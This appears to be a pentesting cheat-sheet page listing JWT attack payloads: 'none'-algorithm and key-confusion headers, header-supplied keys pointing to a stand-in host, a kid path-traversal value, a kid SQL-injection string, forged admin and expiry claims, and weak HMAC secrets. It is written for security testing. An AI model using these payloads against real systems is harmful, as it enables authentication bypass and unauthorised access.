---
title: JWT Attacks
description: >-
  JSON Web Token checks for signature validation, key selection, and claim
  enforcement weaknesses.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# JWT Attacks

## JWT Attack Payloads — Cheat Sheet

{% hint style="info" %}
**What are JWT attacks?**

JWT attacks abuse unsafe assumptions made while parsing or validating a signed token. Common failure points include accepted algorithms, attacker-controlled key references, weak signing keys, and claims that are trusted without verification.
{% endhint %}

Header and claim objects below are components, not complete signed tokens. Encode components with unpadded Base64url and join them as `header.payload.signature`. Changing a signed component normally invalidates the signature; acceptance, not a decoded role value, is the result to verify.

<details open>

<summary>Algorithm Handling</summary>

Only lowercase `none` is the registered unsigned algorithm. The case variants are deliberately invalid inputs for checking rejection, not interchangeable valid identifiers. Algorithm-confusion checks require a validator that accepts an RSA public key as an HMAC key.

{% code title="Unsigned-token header" overflow="wrap" %}
```json
{"alg":"none","typ":"JWT"}
```
{% endcode %}

{% code title="Capitalized unsigned algorithm" overflow="wrap" %}
```json
{"alg":"None","typ":"JWT"}
```
{% endcode %}

{% code title="Uppercase unsigned algorithm" overflow="wrap" %}
```json
{"alg":"NONE","typ":"JWT"}
```
{% endcode %}

{% code title="Mixed-case unsigned algorithm" overflow="wrap" %}
```json
{"alg":"nOnE","typ":"JWT"}
```
{% endcode %}

{% code title="RS256-to-HS256 key confusion" overflow="wrap" %}
```text
{"alg":"HS256","typ":"JWT"} signed using RSA public-key bytes as the HMAC key
```
{% endcode %}

{% code title="RS384-to-HS384 key confusion" overflow="wrap" %}
```text
{"alg":"HS384","typ":"JWT"} signed using RSA public-key bytes as the HMAC key
```
{% endcode %}

</details>

<details open>

<summary>Header-Supplied Keys</summary>

{% code title="Embedded symmetric JWK" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","jwk":{"kty":"oct","k":"cHJvYmU"}}
```
{% endcode %}

Here `k` is unpadded Base64url for the illustrative bytes `probe`, not a literal key string. Sign the token using those same bytes; this weak demonstration key only tests whether a validator incorrectly trusts a header-supplied key.

{% code title="External JWKS location" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","jku":"https://callback.example/.well-known/jwks.json"}
```
{% endcode %}

{% code title="External certificate location" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","x5u":"https://callback.example/key.crt"}
```
{% endcode %}

{% code title="KID path traversal value" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}
```
{% endcode %}

{% code title="KID SQL expression" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"key' UNION SELECT 'secret'--"}
```
{% endcode %}

</details>

<details open>

<summary>Claim Changes</summary>

Preserve the surrounding token structure and vary one claim at a time. Role and email fields are application-specific; issuer and audience must match the application's expected values.

{% code title="Privileged subject and role" overflow="wrap" %}
```json
{"sub":"admin","role":"admin","iat":1700000000}
```
{% endcode %}

{% code title="Long-lived expiration" overflow="wrap" %}
```json
{"exp":9999999999}
```
{% endcode %}

{% code title="Subject and email mismatch" overflow="wrap" %}
```json
{"sub":"victim","email":"other@example.test"}
```
{% endcode %}

{% code title="Issuer substitution" overflow="wrap" %}
```json
{"iss":"trusted-issuer"}
```
{% endcode %}

{% code title="Audience substitution" overflow="wrap" %}
```json
{"aud":"admin-panel"}
```
{% endcode %}

</details>

<details open>

<summary>Signature Validation</summary>

The token strings are concrete negative-validation examples. The HMAC-secret entries describe signing candidates rather than ready-made tokens; generate a signature over the exact encoded header and payload before comparing acceptance.

{% code title="Two-part compact token" overflow="wrap" %}
```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIn0
```
{% endcode %}

{% code title="Empty signature segment" overflow="wrap" %}
```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIn0.
```
{% endcode %}

The first example omits the third segment and is malformed. The second retains all three segments but supplies an empty HS256 signature; it should fail signature verification. Both encode `{"sub":"demo"}`. An unsigned `none` token also has a trailing dot, but requires a different header. `AA==` encodes a zero byte with padding; it is not an empty signature.

{% code title="Empty HMAC secret" overflow="wrap" %}
```text
Sign with empty string as secret
```
{% endcode %}

{% code title="Common HMAC secrets" overflow="wrap" %}
```text
Sign with "secret", "password", "123456"
```
{% endcode %}

</details>
